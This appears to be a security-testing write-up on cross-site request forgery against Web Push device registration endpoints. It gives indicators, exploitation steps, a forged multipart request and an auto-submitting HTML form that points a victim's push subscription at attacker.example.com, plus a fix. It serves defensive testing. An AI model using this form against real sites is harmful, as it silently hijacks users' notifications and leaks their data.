# CSRF on Push Notification Device Registration via Service Worker Endpoint

Web Push notification registration endpoints — particularly those invoked by service workers — are frequently exempted from CSRF protection. When push subscription parameters (`endpoint`, `p256dh_key`, `auth_key`) are attacker-supplied, CSRF attack can silently redirect victim's push notifications to attacker-controlled server. P3 finding with data leak impact.

## Indicators

- `POST` endpoint registers device/push subscriptions and accepts parameters identifying where notifications are delivered
- No CSRF token or state parameter in registration request
- `endpoint`, `p256dh_key`, and `auth_key` values accepted from client without server-side binding to session
- `Content-Type: multipart/form-data` is used (submittable cross-origin via HTML forms)

## Exploitation Methodology

1. On attacker-controlled origin, register push subscription using browser Push API to obtain valid `device_id`, `endpoint`, `p256dh_key`, and `auth_key` pointing to attacker's push server.
2. Intercept target application's push notification registration request.
3. Confirm no CSRF token — remove any candidate token fields and replay.
4. Substitute attacker's Push API values into target application's registration request.
5. Build CSRF form that auto-submits on page load, overwriting victim's push subscription.

## Example Requests

### Forged CSRF request (no token required)

```http
POST /notifications_ajax?action_register_device=1 HTTP/1.1
Host: target.example.com
Cookie: session=<victim_session_cookie>
Content-Type: multipart/form-data; boundary=----FormBoundary

------FormBoundary
Content-Disposition: form-data; name="device_id"

<attacker_device_id>
------FormBoundary
Content-Disposition: form-data; name="permission"

granted
------FormBoundary
Content-Disposition: form-data; name="endpoint"

https://attacker.example.com/push-receiver
------FormBoundary
Content-Disposition: form-data; name="p256dh_key"

<attacker_p256dh_key>
------FormBoundary
Content-Disposition: form-data; name="auth_key"

<attacker_auth_key>
------FormBoundary--
```

## Exploit

```html
<form action="https://target.example.com/notifications_ajax?action_register_device=1"
      method="post" enctype="multipart/form-data" name="csrf">
  <input type="text" name="device_id" value="<attacker_device_id>">
  <input type="text" name="permission" value="granted">
  <input type="text" name="endpoint" value="https://attacker.example.com/push-receiver">
  <input type="text" name="p256dh_key" value="<attacker_p256dh_key>">
  <input type="text" name="auth_key" value="<attacker_auth_key>">
  <script>document.csrf.submit();</script>
</form>
```

## Key Takeaways

- **Service worker endpoints** are common CSRF blind spot — specifically test any endpoint whose `Referer` is `sw.js`.
- `multipart/form-data` does not prevent CSRF via HTML forms.
- When push subscription parameters accepted from client without server-side binding, they enable full subscription hijack.
- Attack overwrites victim's existing push subscription silently.
- Fix: add CSRF token to device registration endpoints regardless of origin context.
